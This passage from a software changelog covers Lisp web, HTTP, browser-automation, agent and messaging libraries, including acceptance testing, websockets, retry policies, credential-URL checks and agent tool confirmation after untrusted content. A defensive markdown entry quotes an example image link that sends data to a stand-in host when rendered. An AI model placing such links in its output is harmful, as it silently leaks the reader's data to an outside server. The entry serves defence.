  longer goes to `HTTPS_PROXY` as a CONNECT. Its URL's host must be loopback by the new exported
  predicate `loopback-host-p`, which decides from the text with no DNS lookup and does not count a
  6to4 or NAT64 address carrying 127.0.0.1. Otherwise `send-request` and `open-response-stream`
  signal the new condition `stay-local-refused` before anything connects. A `:connect-address`
  that is not loopback is refused the same way, and the condition's `stay-local-refused-address`
  is set. A redirect to a host that is not loopback also signals `stay-local-refused` instead of
  being followed or returned. `stay-local-refused-url` names the target, and
  `stay-local-refused-from` names the URL that redirected.

- **dokimasia's worked example: acceptance tests for hyperion's active-search app, written as
  data** (#1028, step 4). The system `dokimasia/examples/active-search` defines the screen
  `contacts`, the case `search-contacts`, the case `contacts-page` and the suite
  `active-search`. `search-contacts` runs once per row of
  `dokimasia/examples/active-search/rows/search.csv`, typing a query and checking the first result
  and the Alpine echo. `contacts-page` takes a screenshot and runs the axe-core audit. `app-target`
  starts the app through `dokimasia/hyperion`, and `run-acceptance` runs the suite, by default at
  desktop and phone width in the light scheme. The audit in the dark scheme is pending #1281,
  because hyperion's dark colours for links and grey text fail it, and its test is skipped until
  then. The tests run in the gate on every leg. When
  `OURANOS_DOKIMASIA_EXAMPLE_OUT` names a directory, the desktop run leaves its report and
  screenshots there, and CI uploads them as the workflow artifact `dokimasia-example-<platform>`.

- **hyperion's `active-search-db` example takes its database as an argument, and has a form that
  adds a contact** (#1282). `hyperion/examples/active-search-db:make-app` and `ensure-db` take an
  optional mnemosyne backend; without one they use the SQLite file beside the example, as
  before. The page has an "Add a contact" form that posts to `/contacts`. The posted fields go
  through `mnemosyne/changeset`: `cast` takes name, email and role, `validate-required` and
  `validate-format` check them, and `insert!` writes the row, stamped by `mnemosyne/id:touch!`.
  The new exported function `add-contact` does this, and the seed rows now go through it too. A
  contact that fails validation, such as one with an empty name or a malformed email, is not
  written, and the form comes back with the error under the field. `make-app` now wraps the app
  in `hyperion/session:wrap-session` and `hyperion/csrf:wrap-csrf`, so every POST to it, the
  search box's `/search` included, needs the session's CSRF token: the `:form` tag adds it to the
  form, and the page's `<body>` sends it to every htmx request as an `hx-headers` value. A POST
  without it is answered 403.

- **dokimasia's worked example checks stored data through `dokimasia/mnemosyne`** (#1282). The
  suite `active-search-db` in `dokimasia/examples/active-search` runs against
  `hyperion/examples/active-search-db` on the target's scratch SQLite database, which its setup
  migrates and seeds with `ensure-db`; `db-app-target` makes the target and `run-db-acceptance`
  runs the suite. The case `add-contact` fills in and submits the add form, CSRF token included,
  for each row of `dokimasia/examples/active-search/rows/add.csv`, and checks the stored row with
  the probe `:stored-contact`. The case `invalid-contact` posts each row of `rows/invalid.csv`,
  which fail validation, checks the error the form shows, and checks with the probe
  `:no-contact-with-email` that no row was written. Both run in the gate on every leg, with no
  Postgres.

- **`aion/uv/process:spawn` takes `:inherit-fds`, and a file descriptor for `:stdin`,
  `:stdout` or `:stderr`** (#1028). `:inherit-fds` is a list of this process's descriptors that
  the child receives as its descriptors 3, 4 and so on, in order; a descriptor given for a
  standard stream becomes that stream in the child, such as a file opened for appending its
  standard error. The caller keeps its own copies and closes them.
- **`aion/windows:spawn-in-job` takes `:inherit-handles`** (#1028). It is a list of raw handles,
  such as pipe ends from `sb-unix:unix-pipe`, that the process gets as its C runtime descriptors
  3, 4 and so on, in order. They are passed in `STARTUPINFO`'s `lpReserved2`, the way the
  Microsoft C runtime passes descriptors to a child, so a program built with that runtime finds
  them with `_get_osfhandle`, and they are added to the list of handles the process inherits.
  Each is inheritable only during the call. The caller keeps its own copies and closes them.
- **`dokimasia`, acceptance tests for an app in a browser, written as data** (#1028, dokimasia
  ADR-0001), a new satellite. `define-screen`, `define-case` (steps, plus rows inline or from a
  CSV or s-expression file through `:rows (:file "…")`), `define-suite` and `define-probe` define
  them; a malformed step signals `invalid-definition` when the case is defined. `run` runs a suite
  against a `url-target` or a `process-target` in a headless browser through `aion/cdp`, as one
  FiveAM test per case and row, and writes `report.txt` and `report.json` to `:out` (default
  `build/dokimasia/`), with screenshots per viewport (`:desktop`, `:phone`) and colour scheme.
  After every step it fails the step on a console error, an uncaught exception, a log entry at
  error level, a same-origin response of 500 or more, or more than `:max-requests-per-url`
  requests to one URL; `:ignore-console` lists known messages. `:expect-stored` with a probe the
  target cannot run is reported as not run. Without a browser the tests are skipped, or fail when
  `OURANOS_REQUIRE_BROWSER=1`. The user guide is `dokimasia/README.md`.
- **dokimasia's `:audit` step checks a page's accessibility with axe-core** (#1028, dokimasia
  ADR-0001). It runs axe-core in the page once for each colour scheme of the run, so contrast is
  checked on the colours the page shows in each, and fails when a rule finds a violation at or
  above `:impact` (`:minor`, `:moderate`, `:serious` or `:critical`; default
  `dokimasia:*audit-impact*`, `:serious`). `:ignore` lists axe-core rule ids to turn off, and
  `:timeout` defaults to `dokimasia:*audit-timeout*` (30 seconds). The failure names each rule,
  its impact, the scheme, how many elements and the first of them. axe-core 4.14.0 (MPL-2.0) is
  vendored unmodified in `dokimasia/vendor/` with its licence, pinned in
  `dokimasia/vendor/ASSETS.pin`, and compiled into the image.
- **`dokimasia/mnemosyne`: ready-made `:expect-stored` probes that read the app's database
  through mnemosyne** (#1028, dokimasia ADR-0001), an aux system that depends on `dokimasia` and
  `mnemosyne`. `define-row-probe` checks that `:table` has a row whose `:match` columns hold the
  step's values, or with `:absent t` that none does; when no row matches, the failure gives the
  other columns' stored values in the rows that match the first column. `define-query-probe`
  runs a mnemosyne query built from the step's values by a function. `:source` is a mnemosyne
  backend, a pool, or a function that returns one when the step runs. Both are local probes, so
  against a `url-target` the step is reported as not run unless the target was made with
  `:local-probes t` or the probe is also given an `:http` form.
- **`dokimasia/hyperion`: a dokimasia target for a hyperion app** (#1028, dokimasia ADR-0001),
  an aux system. `hyperion-target` makes a scratch SQLite database in a new temporary directory,
  calls `:setup` and `:seed` with its mnemosyne backend (and the target's `:users`), calls `:app`
  with it to get the Ring handler, and starts that with `hyperion/server` on a free port
  (`:server` picks the backend). After the run it stops the server, calls `:teardown` and deletes
  the database, also when starting failed part way. Its settle check also waits until htmx has no
  request in flight and no swap still settling, through a listener installed in every page.
  With `:sign-in :session`, a case's user is signed in by adding a session to the app's store
  (`:session-store`, with data from `:session-data`) and setting its cookie, instead of through
  the suite's `:sign-in` steps; `:form`, the default, uses the steps. `current-database` gives a
  probe's `:source` the running target's database, and local probes run against it.
- **dokimasia: a target can prepare each page and sign a user in itself** (#1028). The generic
  functions `target-prepare-page`, called on each row's new page before its first step, and
  `target-sign-in`, which returns how it signed the user in or NIL to have the suite's `:sign-in`
  steps run, are exported for targets defined outside dokimasia, as are `row-target` and
  `row-user`. Both do nothing for the core's own targets.
- **dokimasia's `url-target` takes `:local-probes`** (#1028). With `:local-probes t`, a probe's
  `:local` form runs against an app already running at a URL, such as a local or staging app,
  including one not written in Lisp, whose database the test machine can reach;
  `target-runs-local-probes-p` returns it. The default is NIL, and then such a step is reported
  as not run, as before, with a reason that names `:local-probes t`. dokimasia cannot check
  that the store is the app's: setting it is the caller's statement.
- **`scripts/check-pins.lisp` checks the bytes of every vendored asset** (#1028). Each asset
  block of an `ASSETS.pin` file must name its `file`, and that file must hash to the sha256 or
  sha384 on the asset's first line; a missing file, a missing `file` line or a different hash
  fails the check. `hyperion/assets/vendor/ASSETS.pin` passes unchanged.

- **`aion/dynamic:timed-wait`** waits on an `sb-thread` waitqueue for at most a number of
  seconds and always returns holding the mutex: true when woken, NIL when the time ran out.
  A bare `sb-thread:condition-wait` with `:timeout` returns without the mutex when it times out.
  `aion/schedule`, `aion/cdp`, `hyperion/sidecar`, `hyperion/server-uv` and `mnemosyne`'s pool
  checkout now use it in place of their own copies, and a sweep in `aion/dynamic`'s tests fails
  on a timed `sb-thread:condition-wait` anywhere else in a framework's source (#1267).

- **`aion/cdp`, a Chrome DevTools Protocol client** (#1028, dokimasia ADR-0001), opt-in.
  `find-browser` names the browser: `OURANOS_BROWSER`, then `HYPERION_SMOKE_BROWSER`, then PATH
  and the usual install locations. `launch-browser` starts Chrome or Edge headless
  (`--headless=new`) with a fresh profile in a temporary directory, and connects through
  `--remote-debugging-port=0` and the `DevToolsActivePort` file. It signals an error, before
  starting anything, for an extra argument that sets the headless mode, the remote-debugging
  port or pipe, the profile, or the password store; `browser-command-line` gives the exact
  command line. `fixed-browser-switches` is the list of switches every browser start in the tree
  passes: `--no-first-run`, `--no-default-browser-check`, `--use-mock-keychain` on macOS and
  `--password-store=basic` on Linux, so the browser never opens a Keychain or keyring dialog. On
  Windows the browser runs in a kill-on-close job object, and on Linux under
  `setpriv --pdeathsig KILL` when setpriv is installed. `close-browser` asks the browser to close,
  kills it after five seconds, and deletes its profile; `with-browser` does it in an
  `unwind-protect`. `attach-browser` connects to a running browser's `ws://` endpoint on a
  loopback address only. `new-page`, `close-page`, `navigate` (waits for the load event of the
  new document), `evaluate` (awaits a promise), `wait-for` (`:expression` or `:selector`),
  `query`, `text-of`, `attribute-of`, `click`, `type-text`, `set-viewport`,
  `emulate-color-scheme`, `screenshot` (PNG octets, `:full-page`), and `send` for any other
  method, with `json-object` and `json-get`. Each page keeps its console messages, exceptions,
  log entries and network events in order; `drain-events` returns and clears them, and
  `page-events-dropped` counts what was dropped past `*max-buffered-events*` (10000).
  Conditions: `browser-not-found`, `browser-exited`, `cdp-error` (with `evaluation-error` and
  `element-not-found`), `cdp-timeout`, `target-crashed`, `connection-closed`. Its real-browser
  tests are skipped without a browser and fail when `OURANOS_REQUIRE_BROWSER=1`, which CI now
  sets on every leg. No new external dependency.
- **The browser smoke tests find their browser with `aion/cdp:find-browser`** (#1028). The htmx,
  kit and notice smoke pages in `hyperion/assets/tests` and the embed hand-off in
  `praxeon/web/tests` read `OURANOS_BROWSER` first; `HYPERION_SMOKE_BROWSER` still works. Their
  browser is started with `aion/cdp:fixed-browser-switches` too. The private
  `hyperion/assets/tests::%smoke-browser` is gone.
- **`aion/websocket` has the client's half of the opening handshake** (#1028). `client-key`
  turns 16 random octets from the caller into a `Sec-WebSocket-Key`. `client-request-head` writes
  the opening request, and signals an error for a host, path, origin or protocol that contains CR
  or LF. `parse-response-head` reads the server's answer incrementally, as `:incomplete`, `:head`
  (the status, the headers, and the index where the first frame begins) or `:error`, and refuses
  a head longer than `max-response-head-octets` (16384). `check-server-handshake` checks the
  `101`, `Upgrade`, `Connection` and `Sec-WebSocket-Accept`, and refuses an extension or a
  subprotocol the client did not offer. The system still depends on nothing.
- **`praxeon/trace`: OpenTelemetry spans for every turn, model call and tool call** (#1225). A new
  opt-in system. `praxeon/trace:with-tracing` around code that runs turns records one
  `invoke_agent` span per turn, a `chat` span per model call (model, token counts, finish reason)
  and an `execute_tool` span per tool call (means name, outcome, duration); a sub-agent called
  through `register-agent-as-means` is a child of the tool call that delegated to it. Attribute
  names follow the OpenTelemetry GenAI semantic conventions and are defined in
  `praxeon/src/trace/attributes.lisp`. The turn span records the `aion/log` correlation id
  (`praxeon/trace:*correlation-keys*`, `:request-id` first). Spans carry no prompt, tool argument,
  tool result or answer unless the tracer is made with `make-tracer :capture-content t`, and
  `praxeon/event:*withhold-content*` (a private agent) overrides that. Exporters:
  `make-memory-exporter` for tests and the REPL, and `make-otlp-exporter` /
  `make-otlp-exporter-from-env`, which send OTLP/HTTP JSON to a collector's `/v1/traces` in
  batches from a thread of their own. A failed batch is logged at warn with counts, never
  content, and never delays or fails a turn. `praxeon/docs/user-guide.md` section 15 describes
  sending traces to an OpenTelemetry Collector, Jaeger or Langfuse; its "Run the tests" section
  is now 17, after section 16 on `praxeon/eval`.
- **`praxeon/eval`, an opt-in system that runs an agent against a fixed set of cases, grades
  each run and fails a build when the results get worse** (#1224). `make-case` and
  `load-dataset` (an s-expression file of cases) define the cases; each case runs `:repeats`
  times on a fresh agent and is met when its pass rate reaches `:pass-rate`. The graders are
  `exact-match`, `contains`, `matches-regex`, `trajectory` (the means the agent called, in order,
  exactly or as a set, with optional argument checks, read from the `:tool-call` events through
  an observer) and `rubric`, which asks a judge model for a score and its reasoning; `make-grader`
  makes your own. The judge is configured as its own role, `PRAXEON_JUDGE_*`, through
  `make-judge`. `run-eval` returns a report with each case's pass rate and each run's answer,
  calls, grades, tokens (from the `:usage` events) and duration; `write-report` and
  `load-report` save and read it as JSON, `summary` prints it, and a saved report given to
  `run-eval` as `:baseline` marks the cases that regressed. `gate` decides whether a report
  passes a build, with `:min-pass-rate`, `:max-regressions` and `:max-cases-not-met` (by default
  every case met and none regressed). The grade type and the aggregation are Coalton, in
  `praxeon/eval/core`. The example `praxeon/examples/eval` is an order-support agent and a
  three-case dataset. `praxeon/eval` declares `cl-ppcre`, which dexador already loads.
- **WebSockets on `hyperion/server-uv`** (#376). The new system `hyperion/server-uv/websocket`
  gives a handler `websocket-response`, which checks the opening handshake and returns either a
  `101` that takes the connection over or the `400`, `403` or `426` the request earned. Callbacks
  `:on-open`, `:on-message` (a string for text, an octet vector for binary), `:on-pong` and
  `:on-close` (called once, with code `1006` when the peer sent no close frame) run on the
  server's workers, one at a time per connection; `send-text`, `send-binary`, `ping` and
  `close-websocket` may be called from any thread. Client frames must be masked (else `1002`), text
  must be valid UTF-8 (else `1007`), and a message over `*max-message-octets*` (1 MiB, or
  `:max-message-octets`) is refused with `1009` from its frame header. A close the server starts
  waits `*close-timeout-ms*` (5000) for the peer's answer. A draining `stop` (`:drain-timeout`)
  sends each open WebSocket a close frame with `1001` (going away) before it waits for open
  connections, and waits for the close handshake, so the client sees `1001` rather than `1006`.
  The default origin check,
  `same-origin-p`, refuses a browser page on another host with `403`; pass `:check-origin`
  to change it. Subprotocols are chosen with `:protocols` or `:select-protocol`. No extensions:
  permessage-deflate is not offered. The frame parser and handshake are the pure system
  `hyperion/websocket`.
- **`hyperion/server-uv` can hand a connection to another protocol after a `101`** (#376). A
  response whose body is `make-upgrade` takes the connection over; its `on-open` gets an
  `upgraded`, with `upgraded-write`, `upgraded-wait-writable`, `upgraded-close`,
  `upgraded-after` and the setf-able `upgraded-on-data`, `upgraded-on-close` and
  `upgraded-on-drain` (called once when a draining `stop` begins), and the
  settings `*upgraded-read-high-water-octets*` and `*upgraded-write-high-water-octets*`. The
  `101` head comes from the new `hyperion/http1:encode-switching-protocols`.
- **`clack-handler-uv` supplies `:clack.io`, so `websocket-driver` runs on `:server :uv`**
  (#376). The env of every request carries a socket implementing the `clack-socket` protocol. A
  delayed response that returns without calling its responder, after writing to the socket or
  setting its read callback as `wsd:start-connection` does, now takes the connection over. A
  peer that disconnects without a close frame is not reported to websocket-driver, as on Woo.
- **`praxeon/image:image-request-failed` answers `aion/retry:transience` and
  `aion/retry:retry-after`** (#79), so an app can run `generate-image` under
  `aion/retry:with-retry` and have the service's Retry-After honoured. A 429 is `:transient`, a
  5xx is what `aion/http-client:status-transience` says of its status, and a lost answer is
  `:unknown`, since the image may already have been made and charged for. praxeon still does not
  retry an image request by itself. The MCP task-poll backoff and hyperion's sidecar restart
  schedule now compute their doubling with `aion/retry:retry-delay`; both schedules are unchanged.
- **`praxeon/llm:*retry*`: model, embedding and rerank requests can be retried under an
  `aion/retry` policy** (#79). NIL by default, which changes nothing. Set to a policy,
  `complete`, `embed`, `embed-batch`, `embed-documents`, `embed-query` and `rerank` retry what it
  finds retryable, by default a 408, 425, 429, 503 or 529 or a connection that failed before the
  request was sent, and wait at least the service's `Retry-After`. A call inside another retried
  call is not retried again, and a streamed completion is not retried once any of its text has
  reached `*on-text*`. **`praxeon/conditions:provider-request-failed` gains
  `provider-request-failed-retry-after` and `provider-request-failed-phase`**, and answers
  `aion/retry:transience` and `aion/retry:retry-after`, so an app can also use it with its own
  `aion/retry:with-retry`. A stream refused when it opens now keeps the service's Retry-After too.
- **`praxeon/retrieval:make-contextualizer` takes `:context-function` and `:version`**
  (#1195). The function receives the document's text and a plist of where the chunk is:
  `:document-id`, `:locale`, `:section-id`, `:locator`, `:sub-locator`, `:section-index`,
  `:chunk-index`, `:position` and `:text`, so identical chunks in one document can be told apart,
  which the built-in prompt cannot do. It returns the context itself, or messages to send to the
  provider in place of the built-in prompt. `:version`, a non-empty string, is required with it
  and goes into `contextualizer-id`, so changing it makes every context stale.
- **`praxeon/image:register`, `register-openai-image` and `register-google-image` take
  `:confirm`** and pass it to `register-means` (#1189): NIL, T, an estimate function, or
  `:after-untrusted`. Their `:requires-user-intent` still defaults to T, except with `:confirm
  :after-untrusted`, where it defaults to NIL, so that value can be passed alone. An app that set
  the image means' confirm slot after registering can use the key instead.
- **A hold policy and `continue-turn` can decline a call with the app's own reason,
  `(:decline "text")`** (#1191). The call is not run, as for `:decline`; the model is told the
  text instead of "Not run: the user declined.", and the `:tool-decided` event has `:decision
  :decline` and `:reason` with the text. `continue-turn` takes it as the whole decision or as one
  call's in the alist. An app that approved a call and refused it inside the means, so that its
  log recorded an approval for a call that never ran, can return this instead.
- **`praxeon/actor:run-turn` takes `:on-step-limit :wrap-up`, which makes the last of
  `:max-steps` a tool-free wrap-up instead of failing** (#1182). Without it a turn that used every
  step without an answer signalled `deliberation-failure`. With it, the last step offers no tools
  and asks the model for the best answer from what the turn gathered, and `run-turn` returns that
  answer with a second value of `:wrapped-up`. The wrap-up counts within `:max-steps` and emits
  the usual `:usage` event; the instruction is sent in the system prompt for that call only and is
  not recorded in the history. `run-turn-through` and `continue-turn` take the same key. It needs
  `:max-steps` of at least 2. A wrap-up that asks for tools anyway is not obeyed and the turn
  signals `deliberation-failure`. An app that ran the turn with one step fewer and then a second
  tool-free turn on failure can use this instead.
- **A call held for confirmation after untrusted content says what was read, and where from**
  (#1183). The plist `praxeon/actor:run-turn` passes to an `:on-hold` function, each call in a
  `held-turn`, and the `:tool-held` and `:tool-decided` events now carry `:untrusted`: NIL when
  the turn was clean, otherwise `(:scope :turn|:conversation :delegated ... :sources ((:means
  name :id call-id :scope ...) ...))`. `held-turn-to-json` and `held-turn-from-json` keep it; a
  held turn stored earlier reads back with NIL. An app that registers a spending means with
  `:confirm t :requires-user-intent nil`, which holds it after untrusted content instead of
  refusing it, can now warn the user. `praxeon/docs/confirm.md` has a section on it.
- **`register-means :confirm :after-untrusted`** runs a call as usual in a clean turn and holds it
  for the user's confirmation once untrusted content has entered the turn, or the conversation
  under `:taint-scope :conversation` (#1185). Its `:requires-user-intent` defaults to NIL, and
  passing true with it signals an error.
- **`praxeon/mcp:grant-tools` takes `:requires-user-intent` and `:confirm-after-untrusted`**
  (#1186). `:requires-user-intent` is passed to `register-means` for the tools `:confirm` holds:
  NIL, T, `:all`, or a list of the held tools that keep requiring user intent; left out, the
  default is unchanged. `:confirm-after-untrusted` is a list or `:all` of tools to register with
  `:confirm :after-untrusted`. A name not in the grant, or a tool in both `:confirm` lists,
  signals an error. An app that set `means-entry-requires-user-intent` on granted entries can use
  the key instead.

- **`aion/http-client:send-request` takes an optional `:deadline`, in seconds, for the whole
  round-trip over every redirect** (#1162). Without it a call is bounded only by the connect
  timeout and the per-read timeout, and the read timer starts again on every read, so a server
  that sends a few bytes at a time could hold one call indefinitely. When the deadline passes the
  socket is shut down and the call signals **`aion/http-client:request-deadline-exceeded`**, a
  subclass of `fetch-deadline-exceeded`, so an existing handler for that condition catches it, and
  `fetch-deadline-exceeded-url` and `fetch-deadline-exceeded-deadline` read it. It is
  `fetch-public`'s deadline (#807) and has the same limits: resolving a host name and opening the
  TCP connection are not interrupted, only checked when they return. **Without `:deadline`
  nothing changes.** With it, three things differ, all because the deadline can only shut down a
  socket this client opened:
  - each hop goes over a connection this client opens to the host's first resolved address, as
    `fetch-public` and `open-response-stream` do, rather than through dexador;
  - redirects are followed by this client's own loop for every request, so a hop that changes
    origin drops the credential headers and does not carry a body;
  - **a request that would go through a proxy is refused** with an `http-error`, rather than sent
    directly around it. dexador takes its proxy from `HTTPS_PROXY` or `HTTP_PROXY`; a plaintext
    request to a local host is not proxied (#1091) and is unaffected.

  The interceptors run outside the deadline. With a substituted `:perform`, which opens no socket
  the deadline can reach, the deadline is checked when it returns. The condition names the hop
  the call was on, after a redirect too, and the deadline is checked again between resolving a
  host and connecting to it, so a lookup that outlasts the deadline does not add a connect
  timeout to the wait.
- **The reports of `fetch-deadline-exceeded` and `request-deadline-exceeded` print the URL with
  a query value or a password hidden**, as a request prints it (#844), because a report is what
  reaches a log (#1162). `fetch-deadline-exceeded-url` still returns the URL as given. Code that
  matched a whole URL in the report text of `fetch-public`'s deadline condition will no longer
  find a query value there.
- **`aion/http-client:credential-url-refusal`**, the rule deciding whether a URL is one a
  framework may send a credential to (#1106). It **returns a refusal sentence rather than
  signalling**, so each caller signals its own condition: hermes signals `configuration-error`
  and `hermes/blob` signals `blob-configuration-error`. That is what lets one rule serve both
  without `hermes/blob` depending on hermes core — it does not, and must not start to — and the
  move adds no `:depends-on` anywhere, since both already depend on `aion/http-client`. It takes
  `:setting`, `:example`, `:credential`, `:carried-in` and `:appends-path`, and returns the
  reason, the parsed URI, and the host it approved as local. It lives beside `local-host-p`,
  which is the half of the rule that moved there in #1082.
  **Why one place:** the rule was written twice, and the two copies grew three different holes
  between them — a bracketed IPv6 address in the userinfo, a scheme inside the endpoint, and a
  bucket label in front of the host — each a case the other copy's fix had already closed.

- **aion/path: one function for the name the operating system takes for a path** (#1103). The new
  system `aion/path` exports `native-name`, `directory-pathname`, `separator-p`, `separators` and
  `native-separator`, the separator written between parts: a backslash on Windows, `/` elsewhere.
  `native-name` returns a string unchanged and gives a pathname its `uiop:native-namestring`,
  after a logical pathname is translated; it refuses a wild pathname with an error, and anything
  else, `nil` included, with `type-error`. `directory-pathname` makes a directory pathname from a
  native string or a pathname without parsing the name as a Lisp namestring, which
  `uiop:ensure-directory-pathname` does. As with that function, an empty name, `""` or `#P""`,
  gives the current folder, and on Windows a drive with nothing after it, such as `C:`, gives that
  drive's current folder, not its root. aion/fs, aion/uv, aion/libgit and aion/windows each had
  their own copy of this rule and call `aion/path` now; `aion/uv:native-path` remains, and returns
  what `aion/path:native-name` does. `aion/path` needs only UIOP, so `scripts/fs.lisp` loads it
  before aion/fs.
  - Because the copies are now one function, `aion/fs:delete-tree`, `make-directory-link`,
    `make-file-link`, `link-p` and `delete-link` accept a logical
    pathname and translate it, as aion/uv, aion/libgit and aion/windows already did. Before, they
    signalled an error, because `uiop:native-namestring` refuses a logical pathname. A wild
    pathname is refused with an error, as before, now with the message `aion/path` gives.

- **`aion/http-client:local-host-p` and `aion/http-client:url-host` are exported** (#1082).
  `local-host-p` takes a host name or an IP address in text and says whether only this machine or
  this network can reach it, which is the one question a caller must answer before sending
  credentials in the clear. `url-host` reads a URL's host with `quri`, the parser dexador parses
  a request URL with, and strips the brackets from an IPv6 host so the result can go straight to
  `parse-address`.
  **Both were written twice before this**, in hermes core for a Twilio `api-base` and in
  `hermes/blob` for an S3 endpoint, and the two copies acquired different holes: a bracketed IPv6
  address in the userinfo got past one, a scheme inside the endpoint got past the other, and a
  bucket label in front of the host got past both (#1089, and the review of #1084). Both callers
  now use these.
  **`local-host-p` does not treat a 6to4 or NAT64 address as local**, although
  `address-category` reports each by the IPv4 address it carries, so `2002:7f00:1::` and
  `64:ff9b::7f00:1` are `:loopback` there. That is the right conservative answer for a guard
  deciding whether a destination may be reached at all, and the wrong one here, because both
  reach the IPv4 address through a relay or gateway that need not be this network's.
  `address-category` is unchanged. **Nor is a host spelled as dotted-quad IPv4 with a leading
  zero**, such as `010.8.8.8`: that is the one IPv4 spelling where this tree's parser and the
  system resolver can disagree — the parser reads it as `10.8.8.8` and calls it private — and the
  connection follows the resolver. Other non-canonical spellings (`127.1`, `0x7f.0.0.1`,
  `2130706433`) are **kept**, because they go to the system resolver, which is the same resolver
  the connection uses, so there is no second parser to disagree with.
- **hyperion/kit: an appearance picker for theme, contrast and look** (#981). The new
  package `hyperion/kit/appearance` has five parts:
  - `appearance-picker` writes a POST form with three labelled groups of buttons:
    - theme: System, Light, Dark;
    - contrast: System, Normal, High;
    - look: Flat, Gradient.

    Each button is a submit button with `aria-pressed`, so the form works without script. Its
    text comes from a `:labels` plist, with `*default-picker-labels*` for any key left out.
    With htmx, the buttons sit in a `<fieldset>` that is disabled while a request is in
    flight, so a press made then visibly does nothing. Without that, htmx dropped such a press
    with no sign. `apply-appearance-js` gives focus back to the pressed button when
    the request ends, since disabling it moves focus to the page body.
  - `appearance-from-form` reads the posted body. It checks every value against
    `hyperion/appearance`'s values, and refuses the whole form, returning `nil`, for anything
    else or for a setting posted twice.
  - `merge-appearance` puts the change over the visitor's current settings.
  - `appearance-response-headers` gives the store's `Set-Cookie` and an `HX-Trigger` event,
    `hy-appearance`.
  - `apply-appearance-js` is a script for the page that applies that event without a reload. It
    sets or removes `data-theme`, `data-contrast` and `data-look` on `<html>`, and moves
    `aria-pressed` in every picker on the page.

  `hyperion/appearance` now exports `*themes*`, `*contrasts*` and `*looks*`, the values each
  setting allows. The package's comment shows a handler that answers 400 for a refused form,
  204 with the headers for htmx, and a 303 back to the page otherwise.
- **praxeon/chat-ui: `composer` takes `:action`, the route its form posts to** (#1117). It
  defaults to `/api/message`, the route `praxeon/web` serves, so a page that passes nothing
  posts where it did before. A host app that renders the chat parts in its own page, with its
  routes under a prefix, scoped to one conversation, or with its own `/api/message`, passes its
  route instead of mounting its handler at `/api/message`. `:action` must be a string.
- **`hyperion/markdown:render` takes `:images` and `:links`, for text the app did not write**
  (#1119, part one). `(render text :images nil :links :text)` renders each image as its alt text
  and each link as its text, emitting no `img` element and no `href`. **The defaults are
  unchanged**, so everything rendering trusted content behaves exactly as before.
  **Why an app wants this for untrusted text.** An image is fetched as soon as it is rendered,
  with no click, so a reply holding `![x](https://elsewhere.example/?d=...)` makes the reader's
  machine send that request and whatever the URL carries with it; in a desktop webview with no
  Content-Security-Policy nothing stops it. And in a desktop webview, following a link replaces
  the app's own page with the linked one.
  Both apply to an explicit link or image and to a reference link, and to relative and `mailto`
  URLs as well as `http` and `https`. **An autolink needs neither option**: in the safe mode 3bmd
  never builds one, because the angle brackets are escaped as text before it parses, so
  `<https://host/>` already reaches the output as text — and the only mode that does build one is
  `:allow-html t`, which these options refuse.
  - **`render` now signals `hyperion/markdown:render-option-error` in two new cases**, both of
    them a request it cannot honour:
    `:allow-html t` passed together with `:images nil` or `:links :text`, and any value for
    `:images` other than `t` or `nil`, or for `:links` other than `t` or `:text`. Nothing that
    passes neither new argument can reach either signal, so no existing call changes. It is a
    named condition rather than a plain `error` so an app can catch this misuse and nothing
    else: these are mistakes in the call, not failures to render.
  - `:allow-html t` with either mode is refused because raw HTML is not parsed into the tree
    these options filter: an `img` or `href` written directly in the source survives them, so
    `:images nil` would report no image while the output carried one. The two arguments also
    describe opposite situations — `:allow-html t` is for content the app wrote, these modes for
    content it did not.
  - An unrecognised value is refused because the default is the permissive one, so a typo in a
    security argument must not read as "render everything".

- **hermes: how long a send waits is now hermes's own setting, `*send-connect-timeout*` and
  `*send-read-timeout*`, both 10 seconds** (#1077). Each provider also takes `:connect-timeout`
  and `:read-timeout`, read back with `sendgrid-connect-timeout`, `sendgrid-read-timeout`,
  `twilio-connect-timeout` and `twilio-read-timeout`, and defaulting from the two specials.
  **Nothing changes for an app that sets nothing.** Ten seconds is what SendGrid and Twilio
  already waited: `aion/http-client` passes a timeout to dexador only when one is set, so an
  unset timeout meant dexador's `*default-connect-timeout*` and `*default-read-timeout*`, which
  are both 10. #1077 was filed believing a send with no timeout waited for ever, and that was
  wrong; measured against a socket that accepts a connection and never answers, a send with both
  timeouts `nil` fails after 10.0 seconds. What changes is that the figure is written down here
  and can be set, instead of living in a dependency where an upgrade could move it unnoticed. An
  app that wants to wait longer than 10 seconds for a provider's answer sets
  `*send-read-timeout*`; the default is not raised for everyone, because a hung provider would
  then hold `deliver` longer than it does today. A send cut off by the read timeout **may still
  have been delivered**, because the request reached the provider.
  **What these two do not bound.** The read timeout is the socket's receive timeout, so it limits
  each read and is reset whenever a byte arrives: a provider that sends one byte every nine
  seconds holds `deliver` for as long as it likes, and no setting here ends that. The connect
  timeout bounds the connect and not name resolution. Putting a limit on a whole send remains an
  app's to impose.
- **hermes: `make-twilio` takes `:api-base`, and refuses a base that a request should not carry
  Twilio credentials to** (#1077). It defaults to `https://api.twilio.com/2010-04-01` and exists so a test or
  a local mock can be pointed at. Unlike every other Twilio setting it has **no environment
  default**, and a base of `http://` to any host that is not `localhost`, a loopback, private or
  link-local address, or a name resolving only to those, signals `configuration-error` when the
  provider is made rather than at the first send. Every Twilio request carries the account SID
  and auth token in an `Authorization` header, so a mistyped base would send them in the clear.
  The base is parsed with `quri`, the parser dexador itself uses, and so is the URL a request is
  actually built from, whose scheme and host must be the ones the check approved. Refused: a
  scheme that is not `http` or `https`, any userinfo (whatever the scheme and host, since
  Twilio's API uses none and it hides the real host), a query or fragment (the request's path is
  appended to this value and would land inside them), no host, a bracketed IPv6 host (such a base
  cannot send: the brackets are looked up as a name), an IPv4 host with a leading zero in an
  octet (some stacks read that as octal, so the address checked need not be the one connected
  to), and plaintext `http` to a host this machine or network cannot reach by itself. No refusal
  repeats the value, because it may hold a password.
  **What this does not cover.** A plaintext request judged local still goes through `HTTPS_PROXY`
  or `HTTP_PROXY` if one is set, because dexador applies its proxy default and nothing here
  passes `:proxy`; that is #1091 and it affects `hermes/blob`'s plaintext store the same way.
  `make-sendgrid`'s `:endpoint` has no check at all, which is #1092. **The host is resolved once, when the provider
  is made**, so a provider built while a name resolved locally is not re-checked if that name
  later resolves elsewhere.
  The local-host rule is `aion/http-client:address-category` as used by `hermes/blob` for S3
  endpoints (#970); that it is written in both places is #1082, and the review of #1084 plus
  #1089 found that both copies had holes, which is why that move is a fix rather than a tidy-up.
- **aion/folder-watch: watch a folder and be told when each file has finished being written,
  without the litter sync clients leave** (#996, step 1). `watch-folder` takes a loop, a folder
